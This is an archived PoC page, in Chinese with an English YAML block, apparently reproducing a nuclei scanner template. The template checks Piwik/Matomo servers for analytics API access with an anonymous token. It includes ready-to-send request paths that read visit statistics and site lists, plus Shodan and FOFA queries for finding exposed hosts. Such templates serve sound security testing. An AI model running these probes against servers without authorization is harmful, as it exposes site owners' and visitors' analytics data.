---
title: 'piwik-unauthenticated-access: Piwik/Matomo - Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: matomo
product: piwik
published: '2026-04-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/piwik/piwik-unauthenticated-access.yaml
biupoc_url: https://poc.biu.life/ti/CwKz3taQ6CRVt3JJbbETWD0EMKY0ESDf86B2WUCbx94if9fjQgqryTnnP7zxaGZzsJ-OYU73YVewB70JkfMTdCGbGObfry3NvE4
references:
- https://pentest-tools.com/vulnerabilities-exploits/piwik-matomo-unauthenticated-access_29113
- https://cloud.projectdiscovery.io/?template=piwik-unauthenticated-access
- https://s4e.io/tools/piwikmatomo-unauthenticated-access-1440
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23931472235
- https://matomo.org/faq/general/faq_152/
- https://developer.matomo.org/api-reference/reporting-api
- https://forum.matomo.org/t/unauthorised-access/9809
- https://matomo.org/faq/how-to/faq_20130/
---

# piwik-unauthenticated-access: Piwik/Matomo - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CwKz3taQ6CRVt3JJbbETWD0EMKY0ESDf86B2WUCbx94if9fjQgqryTnnP7zxaGZzsJ-OYU73YVewB70JkfMTdCGbGObfry3NvE4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：piwik
- **收录日期**：2026-04-09
- **PoC 状态**：Public

## 描述

Detected Piwik/Matomo instances exposing analytics data without authentication. When anonymous access was enabled, the API returned visitor statistics, page views, and other sensitive analytics data using the anonymous token.

## PoC

```yaml
id: piwik-unauthenticated-access

info:
  name: Piwik/Matomo - Unauthenticated Access
  author: 0x_Akoko
  severity: high
  description: |
    Detected Piwik/Matomo instances exposing analytics data without authentication. When anonymous access was enabled, the API returned visitor statistics, page views, and other sensitive analytics data using the anonymous token.
  reference:
    - https://developer.matomo.org/api-reference/reporting-api
    - https://matomo.org/faq/general/faq_152/
  metadata:
    verified: true
    max-request: 5
    vendor: matomo
    product: matomo
    shodan-query:
      - http.title:"Piwik"
      - http.title:"Matomo"
    fofa-query:
      - title="Piwik"
      - title="Matomo"
  tags: piwik,matomo,unauth,exposure,misconfig,analytics

http:
  - method: GET
    path:
      - "{{BaseURL}}/index.php?module=API&method=VisitsSummary.get&idSite=1&period=day&date=today&format=json&token_auth=anonymous"
      - "{{BaseURL}}/matomo/index.php?module=API&method=VisitsSummary.get&idSite=1&period=day&date=today&format=json&token_auth=anonymous"
      - "{{BaseURL}}/piwik/index.php?module=API&method=VisitsSummary.get&idSite=1&period=day&date=today&format=json&token_auth=anonymous"
      - "{{BaseURL}}/index.php?module=API&method=SitesManager.getAllSites&format=json&token_auth=anonymous"
      - "{{BaseURL}}/matomo/index.php?module=API&method=SitesManager.getAllSites&format=json&token_auth=anonymous"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "nb_visits"
          - "nb_uniq_visitors"
          - "nb_actions"
          - "idsite"
          - "main_url"
        condition: or

      - type: word
        part: content_type
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 490a004630440220547f37a63db550d3d7dae32f9f8986b6125f275f2d4e0e0d701db25d1bad4c75022077f93b4c8ad0923afb3cfaabbffc97ad80847f5d6caf067170e7f3fb4517cf0b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_piwik-unauthenticated-access-piwik-matomo-unauthenticated-access.yaml`](../../pocs/2026/2026_piwik-unauthenticated-access-piwik-matomo-unauthenticated-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/piwik/piwik-unauthenticated-access.yaml
- https://pentest-tools.com/vulnerabilities-exploits/piwik-matomo-unauthenticated-access_29113
- https://cloud.projectdiscovery.io/?template=piwik-unauthenticated-access
- https://s4e.io/tools/piwikmatomo-unauthenticated-access-1440
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23931472235
- https://matomo.org/faq/general/faq_152/
- https://developer.matomo.org/api-reference/reporting-api
- https://forum.matomo.org/t/unauthorised-access/9809
- https://matomo.org/faq/how-to/faq_20130/
